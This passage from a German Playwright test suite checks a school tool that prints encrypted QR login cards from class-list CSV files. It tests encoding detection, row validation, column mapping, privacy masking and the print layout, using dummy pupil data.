      assert.equal(schmal.seiteZuBreit, 0, 'die Seite lässt sich nicht seitlich verschieben');
      // auch verkleinert bleibt der QR-Code lesbar und richtig
      assert.deepEqual(await original.entschluesseln(await leseQrVonSeite(foto, page.locator('#einzel-vorschau .karte-qr svg')), schluessel), { u: MAX.kennung, p: MAX.passwort });

      // Wird das Fenster breiter, hat die Karte wieder ihre Originalgröße (85 mm = 321 Pixel)
      await page.setViewportSize({ width: 1000, height: 700 });
      await page.waitForFunction(() => Math.abs(document.querySelector('#einzel-vorschau .karte').getBoundingClientRect().width - 85 * 96 / 25.4) < 1);
      // Der Druck ist davon unabhängig: Im Druckbogen misst die Karte immer 85 × 55 mm
      await page.setViewportSize({ width: 330, height: 700 });
      await page.click('#einzel-drucken');
      await page.waitForSelector('#druckbereich[data-bereit="ja"] .karte', { state: 'attached' });
      await page.emulateMedia({ media: 'print' });
      const gedruckt = await page.$eval('#druckbereich .karte', (k) => { const r = k.getBoundingClientRect(); return { breite: r.width * 25.4 / 96, hoehe: r.height * 25.4 / 96 }; });
      assert.ok(Math.abs(gedruckt.breite - 85) <= 0.5 && Math.abs(gedruckt.hoehe - 55) <= 0.5, `im Druck ${gedruckt.breite.toFixed(2)} × ${gedruckt.hoehe.toFixed(2)} mm`);
      assert.deepEqual(fehler, []);
      await context.close();
    });

    // ------------------------------------------------------------------------------------------
    // C. Klassenliste (CSV)
    // ------------------------------------------------------------------------------------------

    test('Klassenliste: Semikolon mit BOM und Umlauten, Komma mit Anführungszeichen, Windows-1252 und Mac Roman aus Excel', async () => {
      const { context, page, fehler, foto } = await oeffne();

      // Semikolon, UTF-8 mit BOM
      await ladeListe(page, Buffer.concat([Buffer.from([0xEF, 0xBB, 0xBF]), Buffer.from('Vorname;Nachname;Klasse;Kennung;Passwort\r\nJürgen;Müßig;5a;juergen.muessig;Löwe=Brücke8\r\nZoë;Çelik;5a;zoe.celik;Stern#19\r\n', 'utf8')]));
      assert.deepEqual(await tabelle(page), [
        ['2', 'Jürgen Müßig', '5a', 'juergen.muessig', 'vorhanden', 'in Ordnung'],
        ['3', 'Zoë Çelik', '5a', 'zoe.celik', 'vorhanden', 'in Ordnung'],
      ]);
      assert.match(await page.innerText('#liste-info'), /Zeichensatz: UTF-8 · Trennzeichen: Semikolon · 2 Zeilen mit Daten/);
      assert.match(await page.innerText('#liste-zusammenfassung'), /Alles in Ordnung: 2 Karten können gedruckt werden/);
      assert.equal(await page.$eval('#liste-zuordnung', (d) => d.open), false, 'bei sicherer Erkennung bleibt die Spalten-Zuordnung zugeklappt');
      assert.ok(await page.isHidden('#liste-hinweise'), 'bei UTF-8 muss nichts geraten werden – kein Hinweis');

      // Komma; Felder in Anführungszeichen enthalten das Trennzeichen, Anführungszeichen und einen Zeilenumbruch
      await ladeListe(page, 'Name,Klasse,Benutzername,Kennwort\n"Muster, Max",5b,max.muster,"Pass,wort ""A"" 1"\n"von der Heide, Lena","5b",lena.heide,"zwei\nzeilen"\n');
      assert.deepEqual(await tabelle(page), [
        ['2', 'Max Muster', '5b', 'max.muster', 'vorhanden', 'in Ordnung'],
        ['3', 'Lena von der Heide', '5b', 'lena.heide', 'vorhanden', 'in Ordnung'],
      ]);
      assert.match(await page.innerText('#liste-info'), /Trennzeichen: Komma/);

      // Excel-Export in Windows-1252 (kein gültiges UTF-8): ü = 0xFC, ß = 0xDF, Ö = 0xD6, € = 0x80
      const win1252 = Buffer.from('Vorname;Nachname;Klasse;Kennung;Passwort\r\nJ\xFCrgen;M\xFC\xDFig;5a;juergen.muessig;Gr\xFC\xDFe-12\x80\r\n\xD6zlem;K\xF6hler;5a;oezlem.koehler;Apfel-7\r\n', 'latin1');
      await ladeListe(page, win1252, 'export.csv');
      assert.deepEqual(await tabelle(page), [
        ['2', 'Jürgen Müßig', '5a', 'juergen.muessig', 'vorhanden', 'in Ordnung'],
        ['3', 'Özlem Köhler', '5a', 'oezlem.koehler', 'vorhanden', 'in Ordnung'],
      ]);
      assert.match(await page.innerText('#liste-info'), /Quelle: export\.csv · Zeichensatz: Windows-1252/);
      assert.match(await page.innerText('#liste-hinweise'), /Zeichensatz geraten werden \(Windows-1252\)[\s\S]*Umlaute in den Namen/, 'geratener Zeichensatz -> Hinweis');

      // Excel am Mac, Format „CSV“: alte Mac-Kodierung (ü = 0x9F, ß = 0xA7, ö = 0x9A, Ä = 0x80)
      const macRoman = Buffer.from('Vorname;Nachname;Klasse;Kennung;Passwort\r\nJ\x9Frgen;M\x9F\xA7ig;5a;juergen.muessig;L\x9Awe=Br\x9Fcke8\r\n\x80nne;K\x9Ahler;5a;aenne.koehler;Apfel-7\r\n', 'latin1');
      await ladeListe(page, macRoman, 'mac-export.csv');
      assert.deepEqual(await tabelle(page), [
        ['2', 'Jürgen Müßig', '5a', 'juergen.muessig', 'vorhanden', 'in Ordnung'],
        ['3', 'Änne Köhler', '5a', 'aenne.koehler', 'vorhanden', 'in Ordnung'],
      ]);
      assert.match(await page.innerText('#liste-info'), /Quelle: mac-export\.csv · Zeichensatz: Mac Roman/);
      assert.match(await page.innerText('#liste-hinweise'), /Zeichensatz geraten werden \(Mac Roman\)/);
      // … und das Passwort mit Umlauten kommt richtig auf die Karte
      const schluessel = original.neuerSchluessel();
      await ladeSchluessel(page, schluessel);
      await page.click('#reiter-liste');
      await page.click('#liste-weiter');
      await bogenFertig(page, '[data-karten="2"]');
      await page.emulateMedia({ media: 'print' });
      const qrText = await leseQrVonSeite(foto, page.locator('#druckbereich .karte').first().locator('.karte-qr svg'));
      await page.emulateMedia({ media: 'screen' });
      assert.deepEqual(await original.entschluesseln(qrText, schluessel), { u: 'juergen.muessig', p: 'Löwe=Brücke8' });
      await geheZu(page, 'liste');

      // Liste entfernen
      await page.click('#liste-entfernen');
      assert.ok(await page.isHidden('#liste-ergebnis'));
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Klassenliste: fehlende Angaben und doppelte Kennungen werden je Zeile gemeldet und nicht gedruckt', async () => {
      const schluessel = original.neuerSchluessel();
      const { context, page, fehler } = await oeffne();
      await ladeSchluessel(page, schluessel);
      await ladeListe(page, [
        'Vorname;Nachname;Klasse;Kennung;Passwort',
        'Mia;Musterfrau;5a;mia.musterfrau;Apfel-Wolke-27',
        'Ben;Beispiel;5a;;Tinte-Mond-42',
        'Tom;Tester;5a;tom.tester;',
        '',
        'Mia;Zweite;5a;MIA.musterfrau;Anderes-Pw-1',
        ';;5a;ohne.name;Regen-Bogen-7',
        'Lea;Leer;5a;lea leer; Rand-Pw-3 ',
      ].join('\r\n'));

      const zeilen = await tabelle(page);
      assert.deepEqual(zeilen.map((z) => z[0]), ['2', '3', '4', '6', '7', '8'], 'Zeilennummern wie in der Tabellenkalkulation; die leere Zeile 5 wird übersprungen');
      assert.match(zeilen[0][5], /Hinweis: Diese Kennung steht noch einmal in Zeile 6/);
      assert.deepEqual(zeilen[1].slice(3), ['fehlt', 'vorhanden', 'Fehler: Kennung fehlt']);
      assert.deepEqual(zeilen[2].slice(3), ['tom.tester', 'fehlt', 'Fehler: Passwort fehlt']);
      assert.match(zeilen[3][5], /Fehler: Kennung doppelt \(steht schon in Zeile 2\)/);
      assert.match(zeilen[4][5], /Hinweis: Kein Name/);
      assert.match(zeilen[5][5], /Hinweis: Kennung enthält ein Leerzeichen/);
      assert.match(zeilen[5][5], /Hinweis: Passwort beginnt oder endet mit einem Leerzeichen/);
      assert.match(await page.innerText('#liste-zusammenfassung'), /3 Karten können gedruckt werden\. 3 Zeilen haben Fehler und werden ausgelassen\./);

      // Gedruckt werden nur die fehlerfreien Zeilen
      await page.click('#liste-weiter');
      await bogenFertig(page);
      assert.equal(await page.evaluate(() => document.body.dataset.tab), 'drucken');
      assert.equal(await page.$eval('#druckbereich', (b) => b.dataset.karten), '3');
      const namen = await page.$$eval('#druckbereich .karte', (karten) => karten.map((k) => k.querySelector('.karte-wert').textContent));
      assert.deepEqual(namen, ['mia.musterfrau', 'ohne.name', 'lea leer']);
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Klassenliste: unbekannte oder fehlende Überschriften -> Spalten von Hand zuordnen', async () => {
      const { context, page, fehler } = await oeffne();

      // Überschriften, die nichts sagen: Zuordnung klappt auf, es gibt noch keine Karten
      await ladeListe(page, 'A;B;C;D\r\nMax Muster;5a;max.muster;Geheim-1234\r\nMia Musterfrau;5a;mia.musterfrau;Apfel-Wolke-27\r\n');
      assert.equal(await page.$eval('#liste-zuordnung', (d) => d.open), true, 'die Spalten-Zuordnung klappt von selbst auf');
      assert.match(await page.innerText('#liste-gruende'), /keine bekannten Überschriften/);
      assert.match(await page.innerText('#liste-zuordnung-fehler'), /Spalte mit der ByCS-Kennung.*Spalte mit dem Passwort/s);
      assert.ok(await page.isDisabled('#liste-weiter'));
      assert.deepEqual(await tabelle(page), []);
      // Spaltenübersicht [Überschrift, Beispiel]: Solange eine Spalte keine Bedeutung hat, könnte darin ein Passwort
      // stehen – dann ist weder ein Zeichen noch die Länge zu sehen.
      const uebersicht = () => page.$$eval('#liste-spalten tbody tr', (zeilen) => zeilen.map((tr) => [tr.cells[1].innerText.trim(), tr.cells[2].innerText.trim()]));
      const ohneSpur = async () => {
        const text = (await uebersicht()).flat().join(' | ');
        assert.ok(!text.includes('Ge') && !text.includes('Ap') && !text.includes('•'), `nichts von einem Passwort in der Spaltenübersicht: ${text}`);
      };
      assert.deepEqual(await uebersicht(), [['–', 'verdeckt'], ['–', 'verdeckt'], ['–', 'verdeckt'], ['–', 'verdeckt']]);
      await ohneSpur();

      // "erste Zeile enthält Überschriften" ankreuzen und Spalten wählen
      await page.check('#liste-kopfzeile');
      // Die Seite fand in dieser Zeile keine bekannte Überschrift – es könnte auch das erste Kind sein: ebenfalls verdeckt
      assert.deepEqual((await uebersicht()).map(([titel]) => titel), ['verdeckt', 'verdeckt', 'verdeckt', 'verdeckt']);
      await page.selectOption('#liste-spalten select[data-spalte="0"]', 'name');
      await page.selectOption('#liste-spalten select[data-spalte="1"]', 'klasse');
      await page.selectOption('#liste-spalten select[data-spalte="2"]', 'kennung');
      assert.match(await page.innerText('#liste-zuordnung-fehler'), /Spalte mit dem Passwort/);
      await page.selectOption('#liste-spalten select[data-spalte="3"]', 'passwort');
      assert.ok(await page.isHidden('#liste-zuordnung-fehler'));
      // erst mit einer Bedeutung (außer Passwort) erscheinen Überschrift und Beispiel
      assert.deepEqual(await uebersicht(), [['A', 'Max Muster'], ['B', '5a'], ['C', 'max.muster'], ['verdeckt', 'verdeckt']]);
      await ohneSpur();
      assert.deepEqual(await tabelle(page), [
        ['2', 'Max Muster', '5a', 'max.muster', 'vorhanden', 'in Ordnung'],
        ['3', 'Mia Musterfrau', '5a', 'mia.musterfrau', 'vorhanden', 'in Ordnung'],
      ]);

      // ganz ohne Überschriften: Haken weg -> auch die erste Zeile ist ein Kind
      await page.uncheck('#liste-kopfzeile');
      assert.deepEqual((await tabelle(page)).map((z) => z[3]), ['C', 'max.muster', 'mia.musterfrau']);
      assert.deepEqual(await uebersicht(), [['–', 'A'], ['–', 'B'], ['–', 'C'], ['–', 'verdeckt']]);

      // Eine Spalte fehlt in der Datei ganz (kein Passwort): klare Meldung, keine Karten
      await ladeListe(page, 'Vorname;Nachname;Klasse;Kennung\r\nMax;Muster;5a;max.muster\r\n');
      assert.equal(await page.$eval('#liste-zuordnung', (d) => d.open), true);
      assert.match(await page.innerText('#liste-gruende'), /keine Spalte für das Passwort erkannt/);
      assert.ok(await page.isDisabled('#liste-weiter'));

      // Zwei Bedeutungen auf derselben Spalte sind nicht möglich: die Auswahl wandert
      await page.selectOption('#liste-spalten select[data-spalte="3"]', 'passwort');
      assert.equal(await page.$eval('#liste-spalten select[data-spalte="3"]', (s) => s.value), 'passwort');
      assert.match(await page.innerText('#liste-zuordnung-fehler'), /Spalte mit der ByCS-Kennung/);
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Klassenliste: Hineinziehen, Einfügen und falsche Dateien', async () => {
      const { context, page, fehler } = await oeffne();
      await geheZu(page, 'liste');
      const { csv } = klassenliste(3);

      // Datei auf die Ablagefläche ziehen
      const zug = await page.evaluateHandle((text) => { const dt = new DataTransfer(); dt.items.add(new File([text], 'gezogen.csv', { type: 'text/csv' })); return dt; }, csv);
      await page.dispatchEvent('#liste-ablage', 'dragover', { dataTransfer: zug });
      assert.ok(await page.$eval('#liste-ablage', (a) => a.classList.contains('ziel')), 'die Ablagefläche zeigt an, dass sie die Datei annimmt');
      await nachListe(page, () => page.dispatchEvent('#liste-ablage', 'drop', { dataTransfer: zug }));
      assert.ok(await page.isVisible('#liste-ergebnis'));
      assert.ok(!(await page.$eval('#liste-ablage', (a) => a.classList.contains('ziel'))));
      assert.match(await page.innerText('#liste-info'), /Quelle: gezogen\.csv/);
      assert.equal((await tabelle(page)).length, 3);
      await page.click('#liste-entfernen');

      // Aus der Tabellenkalkulation kopierte Zellen einfügen (Tabulator-getrennt)
      await page.click('#liste-einfuegen-kasten summary');
      await nachListe(page, () => page.evaluate((text) => {
        const dt = new DataTransfer();
        dt.setData('text/plain', text);
        document.querySelector('#liste-text').dispatchEvent(new ClipboardEvent('paste', { clipboardData: dt, bubbles: true, cancelable: true }));
      }, 'Vorname\tNachname\tKlasse\tKennung\tPasswort\nMax\tMuster\t5a\tmax.muster\tGeheim-1234\n'));
      assert.deepEqual(await tabelle(page), [['2', 'Max Muster', '5a', 'max.muster', 'vorhanden', 'in Ordnung']]);
      assert.match(await page.innerText('#liste-info'), /Quelle: eingefügte Tabelle · .*Trennzeichen: Tabulator/);
      assert.equal(await page.inputValue('#liste-text'), '', 'der eingefügte Text bleibt nicht im Feld stehen');
      await page.click('#liste-entfernen');

      // Wie aus Excel oder LibreOffice kopiert: In der Zwischenablage liegen der Text UND ein Bild der Zellen (als Datei).
      const einfuegen = (ziel, { text = null, bild = false, datei = null }) => page.evaluate(({ ziel, text, bild, datei }) => {
        const dt = new DataTransfer();
        if (text !== null) { dt.setData('text/plain', text); dt.setData('text/html', '<table><tr><td>Zellen</td></tr></table>'); }
        if (bild) dt.items.add(new File([Uint8Array.of(0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0, 0, 0, 0)], 'image.png', { type: 'image/png' }));
        if (datei) dt.items.add(new File([datei.inhalt], datei.name, { type: 'text/csv' }));
        const ereignis = new ClipboardEvent('paste', { clipboardData: dt, bubbles: true, cancelable: true });
        document.querySelector(ziel).dispatchEvent(ereignis);
        return { dateien: ereignis.clipboardData.files.length, typen: Array.from(ereignis.clipboardData.types) };
      }, { ziel, text, bild, datei });
      const tabellenText = 'Vorname\tNachname\tKlasse\tKennung\tPasswort\r\nMax\tMuster\t5a\tmax.muster\tGeheim-1234\r\nMia\tMusterfrau\t5a\tmia.musterfrau\tApfel-Wolke-27\r\n';
      for (const ziel of ['#liste-text', '#liste-ablage']) {
        await page.click('#liste-einfuegen-kasten summary');
        let inhalt;
        await nachListe(page, async () => { inhalt = await einfuegen(ziel, { text: tabellenText, bild: true }); });
        assert.equal(inhalt.dateien, 1, 'das Bild kam als Datei im Einfüge-Ereignis an (sonst prüft dieser Test nichts)');
        assert.ok(await page.isHidden('#liste-fehler'), `${ziel}: keine Fehlermeldung wegen des Bildes`);
        assert.deepEqual((await tabelle(page)).map((z) => z[3]), ['max.muster', 'mia.musterfrau'], `${ziel}: der Text wurde übernommen, das Bild übergangen`);
        assert.match(await page.innerText('#liste-info'), /Quelle: eingefügte Tabelle/);
        assert.equal(await page.inputValue('#liste-text'), '');
        await page.click('#liste-entfernen');
      }
      // Eine im Finder oder Explorer kopierte CSV-Datei: Der Text daneben ist nur ihr Name – die Datei zählt.
      await nachListe(page, () => einfuegen('#liste-ablage', { text: 'kopiert.csv', datei: { name: 'kopiert.csv', inhalt: 'Kennung;Passwort\r\nben.beispiel;Tinte-Mond-42\r\n' } }));
      assert.match(await page.innerText('#liste-info'), /Quelle: kopiert\.csv/);
      assert.deepEqual((await tabelle(page)).map((z) => z[3]), ['ben.beispiel']);
      // Nur ein Bild und kein Text: klare Meldung statt „keine Textdatei“ – und die vorige Liste bleibt nicht stehen
      for (const ziel of ['#liste-text', '#liste-ablage']) {
        await page.click('#liste-einfuegen-kasten summary');
        await nachListe(page, () => einfuegen(ziel, { bild: true }));
        assert.match(await page.innerText('#liste-fehler'), /nur ein Bild der Tabelle angekommen, aber kein Text[\s\S]*CSV UTF-8/);
        assert.ok(await page.isHidden('#liste-ergebnis'));
      }

      // Text ins Feld tippen und per Knopf übernehmen
      await page.click('#liste-einfuegen-kasten summary');
      await page.fill('#liste-text', 'Kennung,Passwort\nmia.musterfrau,Apfel-Wolke-27\n');
      await nachListe(page, () => page.click('#liste-text-uebernehmen'));
      assert.deepEqual((await tabelle(page)).map((z) => z[3]), ['mia.musterfrau']);
      assert.equal(await page.inputValue('#liste-text'), '');
      await page.click('#liste-entfernen');

      // falsche Dateien: Excel-Mappe, PDF, leere Datei
      for (const [name, bytes, muster] of [
        ['klasse.xlsx', Buffer.from([0x50, 0x4B, 0x03, 0x04, 0x14, 0x00, 0x06, 0x00]), /Excel- oder Numbers-Datei, keine CSV-Datei/],
        ['klasse.pdf', Buffer.from('%PDF-1.7\n'), /PDF-Datei/],
        ['leer.csv', Buffer.from(' \r\n'), /Die Liste ist leer/],
      ]) {
        await ladeListe(page, bytes, name);
        assert.ok(await page.isVisible('#liste-fehler'));
        assert.match(await page.innerText('#liste-fehler'), muster);
        assert.ok(await page.isHidden('#liste-ergebnis'));
      }
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Klassenliste: Lässt sich eine neue Liste nicht laden, bleibt die vorige nicht stehen – nie aus Versehen die falsche Klasse drucken', async () => {
      const { context, page, fehler } = await oeffne();
      await ladeSchluessel(page, original.neuerSchluessel());
      for (const [name, bytes, muster] of [
        ['klasse-6b.xlsx', Buffer.from([0x50, 0x4B, 0x03, 0x04, 0x14, 0x00, 0x06, 0x00]), /Excel- oder Numbers-Datei/],
        ['klasse-6b.csv', Buffer.from(' \r\n'), /Die Liste ist leer/],
        ['klasse-6b.pdf', Buffer.from('%PDF-1.7\n'), /PDF-Datei/],
      ]) {
        await ladeListe(page, klassenliste(3).csv, 'klasse-5a.csv');
        await oeffneDruck(page);
        assert.equal(await page.$eval('#druckbereich', (b) => b.dataset.karten), '3', 'Ausgangslage: Klasse 5a ist druckbereit');

        await ladeListe(page, bytes, name);
        const meldung = await page.innerText('#liste-fehler');
        assert.match(meldung, muster);
        assert.match(meldung, /vorher geladene Liste wurde entfernt, damit nicht aus Versehen eine falsche Klasse gedruckt wird/);
        assert.ok(await page.isHidden('#liste-ergebnis'));
        await oeffneDruck(page);
        assert.equal(await page.$eval('#druckbereich', (b) => b.dataset.karten), '0', `${name}: vom Druckbogen ist die alte Klasse verschwunden`);
        assert.ok(await page.isDisabled('#druck-starten'));
        assert.match(await page.innerText('#druck-quelle-liste-text'), /noch keine Liste geladen/);
      }
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Klassenliste und einzelne Karte: Hinweis, dass eine Karte nur gilt, solange das Passwort gilt; eigener Hinweis bei Start- oder Initialpasswörtern', async () => {
      const { context, page, fehler } = await oeffne();
      await geheZu(page, 'liste');
      assert.match(await page.innerText('#liste-passwortwechsel'), /gilt nur, solange das Passwort gilt[\s\S]*endgültiges Passwort[\s\S]*neue Karte[\s\S]*vernichten/);
      await geheZu(page, 'einzeln');
      assert.match(await page.innerText('#einzel-passwortwechsel'), /gilt nur, solange das Passwort gilt[\s\S]*nicht immer wieder ausprobieren/);

      // Spalte „Initialpasswort“ (so heißt sie oft in Listen der Schulverwaltung): Hinweis, Karten trotzdem in Ordnung
      await ladeListe(page, 'Klasse;Familienname;Rufname;Benutzername;Initialpasswort\r\n5a;Muster;Max;max.muster;Geheim-1234\r\n');
      assert.deepEqual(await tabelle(page), [['2', 'Max Muster', '5a', 'max.muster', 'vorhanden', 'in Ordnung']]);
      const hinweis = await page.innerText('#liste-hinweise');
      assert.match(hinweis, /„Initialpasswort“[\s\S]*bei der ersten Anmeldung ändern[\s\S]*endgültiges Passwort/);
      assert.ok(!hinweis.includes('Geheim-1234'));
      // gewöhnliche Passwort-Spalte: kein Hinweis
      await ladeListe(page, 'Kennung;Passwort\r\nmax.muster;Geheim-1234\r\n');
      assert.ok(await page.isHidden('#liste-hinweise'));
      // Wählt die Lehrkraft die Passwort-Spalte von Hand, gilt dasselbe
      await ladeListe(page, 'Kennung;Kennwort;Startkennwort\r\nmax.muster;Geheim-1234;Start-1\r\n');
      assert.ok(await page.isHidden('#liste-hinweise'), 'als Passwort-Spalte gilt zunächst die erste: „Kennwort“');
      // Gemessen in WebKit: Wird die zuvor zugeklappte Spalten-Zuordnung per Programm wieder aufgeklappt, meldet
      // checkVisibility() ihren Inhalt weiter als unsichtbar – obwohl er gezeichnet wird (Bildschirmfoto) und ein Klick
      // an seiner Stelle genau dort ankommt. Das Testwerkzeug verlässt sich auf checkVisibility(); deshalb wird hier
      // zuerst geprüft, dass das Auswahlfeld wirklich erreichbar ist, und dann ohne diese Prüfung gewählt.
      assert.equal(await page.$eval('#liste-zuordnung', (d) => d.open), true);
      const auswahl = page.locator('#liste-spalten select[data-spalte="2"]');
      await auswahl.evaluate((s) => s.scrollIntoView({ block: 'center' }));
      assert.equal(await auswahl.evaluate((s) => { const r = s.getBoundingClientRect(); return r.height > 0 && document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2) === s; }), true, 'das Auswahlfeld ist zu sehen und anklickbar');
      await auswahl.selectOption('passwort', { force: true });
      assert.match(await page.innerText('#liste-hinweise'), /„Startkennwort“/);
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Datenschutz: Namen, Kennungen, Passwörter und Schlüssel stehen nur in Bereichen mit translate="no" – die Übersetzung des Browsers bekommt sie nicht', async () => {
      const schluessel = original.neuerSchluessel();
      const { context, page, fehler } = await oeffne();
      await ladeSchluessel(page, schluessel);
      await page.click('#schluessel-zeigen'); // der Schlüssel steht jetzt lesbar in der Seite
      await fuelleEinzelkarte(page, { name: 'Einzel Übersetzungsprobe', klasse: '5z', kennung: 'einzel.probe', passwort: 'Einzel-Pw-77' });
      await ladeListe(page, 'Vorname;Nachname;Klasse;Kennung;Passwort\r\nListen;Übersetzungsprobe;6y;liste.probe;Liste-Pw-88\r\n', 'klasse-6y.csv');
      await page.click('#liste-weiter');
      await bogenFertig(page, '[data-karten="1"]');
      await geheZu(page, 'pruefen');
      const karte = qrPng(await original.verschluesseln({ u: 'pruef.probe', p: 'Pruef-Pw-99' }, schluessel));
      await page.setInputFiles('#pruefen-bild', { name: 'karte.png', mimeType: 'image/png', buffer: karte });
      await page.waitForSelector('#pruefen-ergebnis[data-ergebnis="OK"]');
      await page.focus('#pruefen-halten');
      await page.keyboard.down('Space'); // Passwort gerade sichtbar

      const geheim = ['Einzel Übersetzungsprobe', 'einzel.probe', 'Einzel-Pw-77', 'Listen Übersetzungsprobe', 'liste.probe', 'klasse-6y.csv', 'pruef.probe', 'Pruef-Pw-99', schluessel];
      const suche = (liste) => {
        const funde = [];
        let stellen = 0;
        const pruefe = (wert, element, wo) => {
          for (const g of liste) {
            if (!String(wert).includes(g)) continue;
            stellen++;
            if (!element.closest('[translate="no"]')) funde.push(`${wo}: ${g}`);
          }
        };
        const lauf = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT);
        for (let knoten = lauf.nextNode(); knoten; knoten = lauf.nextNode()) pruefe(knoten.textContent, knoten.parentElement, `Text in ${knoten.parentElement.tagName}#${knoten.parentElement.id}`);
        for (const feld of document.querySelectorAll('input, textarea')) pruefe(feld.value, feld, `Feld #${feld.id}`);
        for (const element of document.body.querySelectorAll('*')) for (const a of element.attributes) pruefe(a.value, element, `Attribut ${a.name} an ${element.tagName}`);
        return { funde, stellen };
      };
      const ergebnis = await page.evaluate(suche, geheim);
      assert.deepEqual(ergebnis.funde, [], 'jede Stelle mit persönlichen Daten liegt in einem Bereich mit translate="no"');
      assert.ok(ergebnis.stellen >= 10, `Plausibilität: die Suche hat die Stellen gefunden (${ergebnis.stellen})`);
      // Gegenprobe: Ohne die Angabe an der Prüf-Tabelle würde die Suche das bemerken.
      await page.evaluate(() => document.querySelector('#liste-tabelle').removeAttribute('translate'));
      assert.ok((await page.evaluate(suche, geheim)).funde.some((f) => f.includes('liste.probe')));
      await page.keyboard.up('Space');
      assert.deepEqual(fehler, []);
      await context.close();
    });

    test('Klassenliste: Beispiel-Datei herunterladen, wieder laden und eine Karte daraus entschlüsseln', async () => {
      const schluessel = original.neuerSchluessel();
      const { context, page, fehler, foto } = await oeffne();
      await ladeSchluessel(page, schluessel);
      await geheZu(page, 'liste');
      const [download] = await Promise.all([page.waitForEvent('download'), page.click('#liste-beispiel')]);
      assert.equal(download.suggestedFilename(), 'beispiel-klassenliste.csv');
      const bytes = await readFile(await download.path());
      assert.deepEqual([...bytes.subarray(0, 3)], [0xEF, 0xBB, 0xBF], 'mit Kennzeichen am Anfang, damit Excel die Umlaute richtig zeigt');

      await ladeListe(page, bytes, 'beispiel-klassenliste.csv');
      const zeilen = await tabelle(page);
      assert.equal(zeilen.length, 6);
      assert.ok(zeilen.every((z) => z[5] === 'in Ordnung'), 'alle Beispielzeilen sind in Ordnung');
      assert.deepEqual(zeilen.map((z) => z[1]), ['Mia Musterfrau', 'Ben Beispiel', 'Jürgen Müßig', 'Çağla Özdemir', 'Lena von der Heide', 'Tom Tester']);

      await page.click('#liste-weiter');
      await bogenFertig(page);
      await page.emulateMedia({ media: 'print' });
      // Karte 5 hat ein Passwort mit Semikolon und Anführungszeichen – kommt es heil durch CSV, Verschlüsselung und QR-Code?
      const qrText = await leseQrVonSeite(foto, page.locator('#druckbereich .karte').nth(4).locator('.karte-qr svg'));
      assert.deepEqual(await original.entschluesseln(qrText, schluessel), { u: 'lena.vonderheide', p: 'Semi;kolon"55' });
      assert.deepEqual(fehler, []);
      await context.close();
    });

    // ------------------------------------------------------------------------------------------
    // D. Druckbogen
    // ------------------------------------------------------------------------------------------

    test('Druck: 23 Karten -> 3 Blätter; jede Karte misst im Druck 85 × 55 mm; 2 Spalten × 5 Reihen', async () => {
      const schluessel = original.neuerSchluessel();
      const { kinder, csv } = klassenliste(23);
      const { context, page, fehler, foto } = await oeffne();
      await ladeSchluessel(page, schluessel);
      await ladeListe(page, csv);
      await page.click('#liste-weiter');
      await bogenFertig(page);
      assert.match(await page.innerText('#druck-umfang'), /23 Karten auf 3 Blättern \(A4\)/);
      assert.match(await page.innerText('#tab-drucken'), /100 %.*Tatsächliche Größe/s, 'Hinweis auf die richtige Größe im Druckfenster');

      await page.emulateMedia({ media: 'print' });
      const blaetter = await vermesseBogen(page);
      assert.deepEqual(blaetter.map((b) => b.length), [10, 10, 3], 'Seitenumbruch nach je 10 Karten');
      for (const [nr, karten] of blaetter.entries()) {
        for (const [i, k] of karten.entries()) {
          assert.ok(Math.abs(k.breite - 85) <= 0.5, `Blatt ${nr + 1}, Karte ${i + 1}: Breite ${k.breite.toFixed(2)} mm`);
          assert.ok(Math.abs(k.hoehe - 55) <= 0.5, `Blatt ${nr + 1}, Karte ${i + 1}: Höhe ${k.hoehe.toFixed(2)} mm`);
          // Lage im Raster: Spalte 0/1, Reihe 0..4; Raster 85 × 55 mm ohne Lücken
          const spalte = i % 2;
          const reihe = Math.floor(i / 2);
          assert.ok(Math.abs((k.x - karten[0].x) - spalte * 85) <= 0.3, `Blatt ${nr + 1}, Karte ${i + 1}: steht in Spalte ${spalte + 1}`);
          assert.ok(Math.abs((k.y - karten[0].y) - reihe * 55) <= 0.3, `Blatt ${nr + 1}, Karte ${i + 1}: steht in Reihe ${reihe + 1}`);
        }
        assert.ok(Math.abs(karten[0].y) <= 0.3, 'der Bogen beginnt ohne eigenen Abstand oben (den Rand setzt die Seite)');
      }
      // Nur der Bogen wird gedruckt – Kopf, Reiter, Formulare und Fuß nicht
      assert.deepEqual(await page.$$eval('body > *', (alle) => alle.filter((e) => getComputedStyle(e).display !== 'none').map((e) => e.id)), ['druckrahmen']);
      // Breitenbedarf: 170 mm Karten, mittig -> links und rechts gleich viel Rand
      const rand = await page.$eval('#druckbereich .bogen', (b) => { const r = b.getBoundingClientRect(); return { links: r.left, rechts: document.documentElement.clientWidth - r.right }; });
      assert.ok(Math.abs(rand.links - rand.rechts) <= 1, 'der Bogen steht waagrecht mittig');

      // Inhalt jeder Karte: Name, Klasse, Kennung, Hinweiszeile, Schlüssel-Kennung – und ein QR-Code, der zum Kind gehört
      const kennung = await original.schluesselKennung(schluessel);
      const texte = await page.$$eval('#druckbereich .karte', (karten) => karten.map((k) => k.innerText));
      for (const [i, kind] of kinder.entries()) {
        assert.ok(texte[i].includes(`${kind.vorname} ${kind.nachname}`), `Karte ${i + 1}: Name`);
        assert.ok(texte[i].includes('Klasse 5a'), `Karte ${i + 1}: Klasse`);
        assert.ok(texte[i].includes(kind.kennung), `Karte ${i + 1}: Kennung`);
        assert.ok(texte[i].includes('QR-Code ruhig vor die Kamera halten'), `Karte ${i + 1}: Hinweiszeile`);
        assert.ok(texte[i].includes(`Schlüssel ${kennung}`), `Karte ${i + 1}: Schlüssel-Kennung`);
      }
      for (const i of [0, 9, 10, 22]) {
        const qrText = await leseQrVonSeite(foto, page.locator('#druckbereich .karte').nth(i).locator('.karte-qr svg'));
        assert.deepEqual(await original.entschluesseln(qrText, schluessel), { u: kinder[i].kennung, p: kinder[i].passwort }, `Karte ${i + 1}: QR-Code gehört zu diesem Kind`);
      }
      assert.deepEqual(fehler, []);
      await context.close();
    });

